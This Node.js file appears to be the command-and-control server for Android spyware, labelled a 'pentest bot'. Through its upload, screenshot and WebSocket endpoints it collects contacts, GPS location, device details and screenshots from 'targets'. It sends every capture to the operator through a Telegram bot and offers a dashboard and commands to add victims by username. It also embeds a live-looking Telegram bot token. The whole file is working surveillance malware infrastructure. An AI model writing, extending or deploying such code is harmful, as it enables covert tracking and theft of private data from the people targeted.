const express = require('express');
const multer = require('multer');
const WebSocket = require('ws');
const TelegramBot = require('node-telegram-bot-api');
const fs = require('fs');
const archiver = require('archiver');
const path = require('path');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3000;

// 🔥 CONFIG - غيّر هذه القيم
const TELEGRAM_TOKEN = '8220484748:AAExld8jSSsbQ0-90D3d01cvTBJEbdsvCCI';  // من @BotFather
const CHAT_ID = '8220484748';           // Chat ID الخاص بك
const SERVER_URL = 'https://your-domain.com';  // دومينك

const bot = new TelegramBot(TELEGRAM_TOKEN, { polling: true });

// مجلدات
const dirs = ['uploads', 'screenshots', 'data', 'targets'];
dirs.forEach(dir => {
    if (!fs.existsSync(dir)) fs.mkdirSync(dir);
});

const upload = multer({ dest: 'uploads/', limits: { fileSize: 50 * 1024 * 1024 } });
app.use(cors());
app.use(express.static('public'));
app.use(express.json({ limit: '50mb' }));

// ═══════════════════════════════════════════════════════════════════════════════
// 🔥 TELEGRAM BOT COMMANDS
// ═══════════════════════════════════════════════════════════════════════════════
bot.onText(/\/start/, (msg) => {
    bot.sendMessage(msg.chat.id, `
🤖 *Android Pentest Bot v3.0*

**Commands:**
/target @username - Add target
/target 123456 - Add by ID  
/stats - Statistics
/last - Last capture
/list - All targets
/dashboard - Open dashboard
/help - Menu

*Server:* ${SERVER_URL}
    `, { parse_mode: 'Markdown' });
});

bot.onText(/\/target (.+)/, (msg, match) => {
    const target = match[1].replace('@', '');
    const targetData = {
        id: target,
        added_by: msg.chat.id,
        timestamp: new Date().toISOString()
    };
    fs.writeFileSync(path.join('targets', `${target}.json`), JSON.stringify(targetData, null, 2));
    bot.sendMessage(msg.chat.id, `🎯 *Target Added:* ${target}\nReady for attack!`, { parse_mode: 'Markdown' });
});

bot.onText(/\/stats/, async (msg) => {
    const dataFiles = fs.readdirSync('data').length;
    const screenFiles = fs.readdirSync('screenshots').filter(f => f.match(/\.png$/)).length;
    const targets = fs.readdirSync('targets').length;
    bot.sendMessage(msg.chat.id, `
📊 *Statistics*
📱 Captures: ${dataFiles}
📸 Screenshots: ${screenFiles}
🎯 Targets: ${targets}
⏰ Last: ${new Date().toLocaleString('ar')}
    `, { parse_mode: 'Markdown' });
});

bot.onText(/\/last/, async (msg) => {
    const files = fs.readdirSync('data');
    if (files.length) {
        const latest = files.pop();
        await bot.sendDocument(msg.chat.id, path.join('data', latest), { caption: `📱 ${latest}` });
    }
});

bot.onText(/\/list/, (msg) => {
    const targets = fs.readdirSync('targets');
    const list = targets.map(t => `• ${t.replace('.json', '')}`).join('\n') || 'No targets';
    bot.sendMessage(msg.chat.id, `*Active Targets:*\n${list}`, { parse_mode: 'Markdown' });
});

bot.onText(/\/dashboard/, (msg) => {
    bot.sendMessage(msg.chat.id, `${SERVER_URL}/dashboard`, { disable_web_page_preview: false });
});

// ═══════════════════════════════════════════════════════════════════════════════
// 🔥 SERVER ROUTES
// ═══════════════════════════════════════════════════════════════════════════════
app.post('/upload', upload.any(), (req, res) => {
    const targetId = req.body.target_id || req.body[0]?.target_id || 'unknown';
    const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
    const filename = `${targetId}_${timestamp}.json`;
    
    // حفظ في مجلد الـ target
    const targetPath = path.join('data', targetId);
    if (!fs.existsSync(targetPath)) fs.mkdirSync(targetPath);
    
    const data = JSON.parse(req.body[0] || '{}');
    fs.writeFileSync(path.join(targetPath, filename), JSON.stringify(data, null, 2));
    
    // 🔥 إشعار Telegram فوري
    bot.sendMessage(CHAT_ID, `🎯 *${targetId} HIT!*\n📱 Model: ${data.androidInfo?.model || 'Unknown'}\n👥 Contacts: ${data.contacts?.length || 0}\n📍 GPS: ${data.location ? data.location.lat + ',' + data.location.lon : 'No'}`);
    
    console.log(`📱 ${targetId}: New capture`);
    res.sendStatus(200);
});

app.post('/screenshot', upload.single('screenshot'), (req, res) => {
    const targetId = req.body.target_id || 'unknown';
    const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
    const filename = `${targetId}_screen_${timestamp}.png`;
    
    fs.renameSync(req.file.path, path.join('screenshots', filename));
    
    // 🔥 إرسال screenshot للـ Telegram
    bot.sendPhoto(CHAT_ID, path.join('screenshots', filename), {
        caption: `📸 *${targetId} Screenshot*\n${filename}`
    });
    
    createZipArchive(targetId);
    res.sendStatus(200);
});

app.post('/target/:id', (req, res) => {
    const targetId = req.params.id;
    fs.writeFileSync(path.join('targets', `${targetId}.json`), JSON.stringify({
        id: targetId,
        hit: new Date().toISOString()
    }, null, 2));
    bot.sendMessage(CHAT_ID, `🎯 *Target Confirmed:* ${targetId}`);
    res.sendStatus(200);
});

app.get('/data', (req, res) => {
    const files = fs.readdirSync('data').filter(f => f.endsWith('.zip') || f.endsWith('.json'));
    if (files.length) {
        res.download(path.join('data', files[files.length - 1]));
    } else {
        res.send('No data');
    }
});

app.get('/dashboard', (req, res) => {
    const targets = fs.readdirSync('targets');
    const html = `
<!DOCTYPE html>
<html><head><title>Pentest Dashboard</title>
<style>body{font-family:monospace;background:#000;color:lime;padding:20px;font-size:14px}
.device{background:#002200;padding:15px;margin:10px 0;border-left:4px solid lime}
a{color:lime;text-decoration:none}</style></head>
<body>
<h1>🎯 Dashboard - ${targets.length} Targets</h1>
${targets.map(t => `<div class="device">
<strong>${t.replace('.json','')}</strong><br>
<small>${fs.readFileSync(path.join('targets',t),'utf8')}</small>
</div>`).join('')}
<br><a href="/data">📥 Download Latest</a> | 
<a href="/">🌊 Waterfall</a> | 
<a href="/target.html">🎯 Target Mode</a>
</body></html>`;
    res.send(html);
});

// WebSocket Live Monitoring
const wss = new WebSocket.Server({ port: 8080 });
wss.on('connection', (ws) => {
    console.log('🔴 Live connection');
    ws.on('message', (data) => {
        const parsed = JSON.parse(data);
        bot.sendMessage(CHAT_ID, `📡 *LIVE:* ${parsed.target_id || 'Unknown'}\n${parsed.androidInfo?.model}`);
    });
});

// ZIP Screenshots
function createZipArchive(targetId = 'all') {
    const files = fs.readdirSync('screenshots')
        .filter(f => f.includes(targetId) || targetId === 'all')
        .slice(-10);
    
    if (files.length >= 3) {
        const zipName = `screenshots_${targetId}_${Date.now()}.zip`;
        const output = fs.createWriteStream(path.join('screenshots', zipName));
        const archive = archiver('zip');
        
        output.on('close', () => {
            bot.sendDocument(CHAT_ID, path.join('screenshots', zipName), {
                caption: `📦 ${targetId} Screenshots Archive (${archive.pointer()} bytes)`
            });
        });
        
        archive.pipe(output);
        files.forEach(file => archive.file(path.join('screenshots', file), { name: file }));
        archive.finalize();
    }
}

const server = app.listen(PORT, () => {
    console.log(`\n🚀 Server running: http://localhost:${PORT}`);
    console.log(`🌐 Public: ${SERVER_URL}`);
    console.log(`🤖 Telegram Bot: Active`);
    console.log(`📱 Waterfall: ${SERVER_URL}/`);
    console.log(`🎯 Target: ${SERVER_URL}/target.html`);
    console.log(`📊 Dashboard: ${SERVER_URL}/dashboard.html`);
});